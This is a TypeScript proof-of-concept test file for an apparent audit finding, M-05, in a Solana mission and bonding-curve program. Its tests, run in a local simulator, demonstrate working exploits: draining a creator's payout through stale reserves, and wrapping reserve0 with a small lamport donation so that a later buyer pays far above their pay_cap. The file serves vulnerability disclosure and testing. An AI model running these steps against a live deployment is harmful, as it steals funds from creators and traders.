// M-05: migrate() sends reserve0 SOL and reserve1 tokens to the executor but leaves both
// reserves unchanged in the state. If trading is reopened afterwards (ban_active +
// switch_ban_to_failed, see M-03), sell() prices tokens against SOL that is gone:
//
//   missionx_state.reserve0 -= sol_out;      // accounting only, unchecked
//   missionx_state.reserve1 += sell_amount;
//   missionx_state.sub_lamports(sol_out)?;   // real lamports: only payout + rent are left
//
// so holders are paid out of the creator's payout.
//
// The same unchecked subtraction can be reached on a completed mission whose payout is
// already gone. There sub_lamports is the only thing that stops the wrap, and anyone can
// get past it by donating lamports to the PDA. The wrapped reserve0 then breaks buy():
// pay_cap is checked before the amount is recomputed from migration_threshold - reserve0.
import { test } from "node:test";
import assert from "node:assert/strict";
import { SystemProgram, type Keypair } from "@solana/web3.js";
import {
  anchorErrorName,
  ata,
  buy,
  fetchMission,
  fullSolReserve,
  fullTokenReserve,
  getAmountIn,
  lamports,
  moderateAccounts,
  moderatorPda,
  newTrader,
  prepareMigrate,
  sell,
  sellIx,
  send,
  sendExpectFail,
  setupProtocol,
  snapshot,
  sol,
  TOKEN_PROGRAM,
  tokenBalance,
  tradableMission,
  type Env,
  type Mission,
} from "../helpers/index.js";

const TOKEN = 1_000_000_000n; // 9 decimals
const inSol = (l: bigint) => `${(Number(l) / 1e9).toFixed(4)} SOL`;

/** Accepted mission whose token was bought up to the threshold by one trader and migrated. */
async function migratedMission(env: Env, payout: bigint) {
  const mission = await tradableMission(env, { payout });
  const rent = lamports(env.svm, mission.state) - payout;
  const trader = newTrader(env, mission.mint);
  await buy(env, mission, trader, 900_000_000n * TOKEN);
  send(env.svm, [await prepareMigrate(env, mission)], [env.executor]);

  const s = snapshot(env, mission, trader);
  assert.deepEqual(s.state.missionxStatus, { accepted: {} });
  assert.deepEqual(s.state.tradeStatus, { migrated: {} });
  assert.equal(s.reserve0, sol(82.2), "reserve0 is stale: the SOL is already with the executor");
  assert.equal(s.missionSol, rent + payout, "only rent and the payout are left");
  return { mission, trader, rent };
}

/** The player did not deliver, so the moderator bans the mission and fails it. */
async function banAndFail(env: Env, mission: Mission, banSell = true) {
  const accounts = moderateAccounts(env, mission);
  send(
    env.svm,
    [
      await env.program.methods.banActive(banSell).accountsStrict(accounts).instruction(),
      await env.program.methods.switchBanToFailed(false).accountsStrict(accounts).instruction(),
    ],
    [env.moderator],
  );
  assert.deepEqual(fetchMission(env, mission).tradeStatus, { open: {} });
}

test("M-05: a holder sells into a migrated mission and drains the creator's payout", async () => {
  const env = await setupProtocol();
  const payout = sol(10);
  const { mission, trader, rent } = await migratedMission(env, payout);
  await banAndFail(env, mission);

  const before = snapshot(env, mission, trader);
  console.log(`before sell: reserve0 = ${inSol(before.reserve0)}, real balance = ${inSol(before.missionSol)} (payout + rent)`);

  const target = payout - 1_000n; // stay just below the payout to keep the PDA rent-exempt
  const amount = getAmountIn(target, fullTokenReserve(before.state), fullSolReserve(before.state));
  await sell(env, mission, trader, amount);

  const after = snapshot(env, mission, trader);
  const profit = after.traderSol - before.traderSol;
  console.log(`after sell:  reserve0 = ${inSol(after.reserve0)}, real balance = ${inSol(after.missionSol)}`);
  console.log(`trader received ${inSol(profit)} for ${Number(amount / TOKEN) / 1e6}M tokens`);
  assert.ok(after.missionSol - rent <= 1_000n, "the payout is gone");
  assert.ok(profit > (payout * 98n) / 100n);
});

test("M-05: reserve0 itself wraps when payout tokens are sold on top (payout = 100 SOL)", async () => {
  const env = await setupProtocol();
  const { mission, trader } = await migratedMission(env, sol(100));
  await banAndFail(env, mission);

  // the trader returns everything bought on the curve: reserve0 goes back to ~0
  await sell(env, mission, trader, snapshot(env, mission, trader).traderTokens);
  const before = snapshot(env, mission, trader);
  assert.ok(before.reserve0 < 1_000n, `reserve0 = ${before.reserve0}`);

  // the creator's 5M payout tokens were never bought on the curve
  const creator: Keypair = mission.creator;
  const tokens = tokenBalance(env.svm, ata(creator.publicKey, mission.mint));
  assert.equal(tokens, 5_000_000n * TOKEN);
  await sell(env, mission, creator, tokens);

  const after = snapshot(env, mission, trader);
  const solOut = before.missionSol - after.missionSol;
  console.log(`\nsell of 5M payout tokens: sol_out = ${inSol(solOut)}, reserve0 ${before.reserve0} -> ${after.reserve0}`);
  assert.ok(solOut > before.reserve0);
  assert.equal(after.reserve0, 2n ** 64n + before.reserve0 - solOut, "reserve0 wrapped");
});

/** complete_missionx(true) by the moderator; the ATAs must already exist. */
async function complete(env: Env, mission: Mission & { player: Keypair }) {
  const ix = await env.program.methods
    .completeMissionx(true)
    .accountsStrict({
      moderator: env.moderator.publicKey,
      config: env.config,
      missionxState: mission.state,
      missionxCreator: mission.creator.publicKey,
      player: mission.player.publicKey,
      feeRecipient: env.feeRecipient.publicKey,
      moderatorConfig: moderatorPda(env.moderator.publicKey),
      tokenMint: mission.mint,
      tokenProgram: TOKEN_PROGRAM,
      tokenVaultPda: mission.vault,
      creatorAta: ata(mission.creator.publicKey, mission.mint),
      playerAta: ata(mission.player.publicKey, mission.mint),
      systemProgram: SystemProgram.programId,
    })
    .instruction();
  send(env.svm, [ix], [env.moderator]);
}

test("M-05: a small donation lets the creator wrap reserve0, and the next buyer pays far above pay_cap", async () => {
  const env = await setupProtocol();
  const mission = await tradableMission(env);
  const { creator, player } = mission;
  const trader = newTrader(env, mission.mint);

  // threshold reached, mission completed: payout and payout tokens are distributed
  await buy(env, mission, trader, 900_000_000n * TOKEN);
  await prepareMigrate(env, mission); // used here only to create the ATAs
  await complete(env, mission);
  assert.deepEqual(fetchMission(env, mission).tradeStatus, { migrationRequired: {} });

  // the moderator fails the mission anyway; ban_sell = false gets past the check (M-03)
  await banAndFail(env, mission, false);
  await sell(env, mission, trader, snapshot(env, mission, trader).traderTokens);

  // without a donation sub_lamports stops the creator's sale
  const start = snapshot(env, mission, creator);
  assert.equal(start.reserve0, 1n);
  assert.equal(start.traderTokens, 5_000_000n * TOKEN);
  const ix = await sellIx(env, mission, creator.publicKey, start.traderTokens, 0n);
  assert.equal(anchorErrorName(sendExpectFail(env.svm, [ix], [creator])), "ArithmeticOverflow");
  const beforeDonation = lamports(env.svm, creator.publicKey);

  // with a donation the same sale succeeds and reserve0 wraps
  const donation = sol(0.14);
  send(
    env.svm,
    [SystemProgram.transfer({ fromPubkey: creator.publicKey, toPubkey: mission.state, lamports: donation })],
    [creator],
  );
  await sell(env, mission, creator, start.traderTokens);
  const wrapped = snapshot(env, mission, creator);
  const attackCost = beforeDonation - wrapped.traderSol;
  console.log(`\ndonated ${inSol(donation)}, net cost ${inSol(attackCost)}, reserve0 ${start.reserve0} -> ${wrapped.reserve0}`);
  assert.ok(wrapped.reserve0 > 2n ** 63n, "reserve0 wrapped");
  assert.ok(attackCost < sol(0.01), "the donation comes back through the sale");

  // the victim wants 1000 tokens for at most 0.01 SOL
  const victim = newTrader(env, mission.mint);
  const payCap = sol(0.01);
  const before = snapshot(env, mission, victim);
  await buy(env, mission, victim, 1_000n * TOKEN, payCap);
  const after = snapshot(env, mission, victim);
  const paid = before.traderSol - after.traderSol;
  console.log(`victim: wanted 1000 tokens, pay_cap ${inSol(payCap)}`);
  console.log(`victim: got ${after.traderTokens / TOKEN} tokens, paid ${inSol(paid)}`);
  assert.ok(paid > sol(83));
  assert.ok(after.traderTokens > 700_000_000n * TOKEN);

  // the player's payout tokens are now worth many times more, paid with the victim's SOL
  const playerBefore = snapshot(env, mission, player);
  await sell(env, mission, player, playerBefore.traderTokens);
  const playerGain = lamports(env.svm, player.publicKey) - playerBefore.traderSol;
  console.log(`player sells 10M payout tokens for ${inSol(playerGain)}`);

  // the PDA no longer covers the curve, so the victim cannot sell everything back
  const all = await sellIx(env, mission, victim.publicKey, after.traderTokens, 0n);
  assert.equal(anchorErrorName(sendExpectFail(env.svm, [all], [victim])), "ArithmeticOverflow");

  // best case for the victim: take out all SOL that is left above rent
  const left = snapshot(env, mission, victim);
  const rent = start.missionSol - start.reserve0;
  const available = left.missionSol - rent - 1_000n;
  const amount = getAmountIn(available, fullTokenReserve(left.state), fullSolReserve(left.state));
  await sell(env, mission, victim, amount);
  const loss = before.traderSol - lamports(env.svm, victim.publicKey);
  console.log(`victim cannot sell everything back; after taking all SOL left, final loss ${inSol(loss)}`);
  assert.ok(playerGain > sol(1));
  assert.ok(loss > playerGain);
});

test("M-05 control: without ban + switch_ban_to_failed a migrated mission cannot be sold", async () => {
  const env = await setupProtocol();
  const { mission, trader } = await migratedMission(env, sol(10));
  const res = sendExpectFail(env.svm, [await sellIx(env, mission, trader.publicKey, TOKEN, 0n)], [trader]);
  assert.equal(anchorErrorName(res), "MissionxNotTradable");
  console.log("\ncontrol: sell rejected with MissionxNotTradable");
});
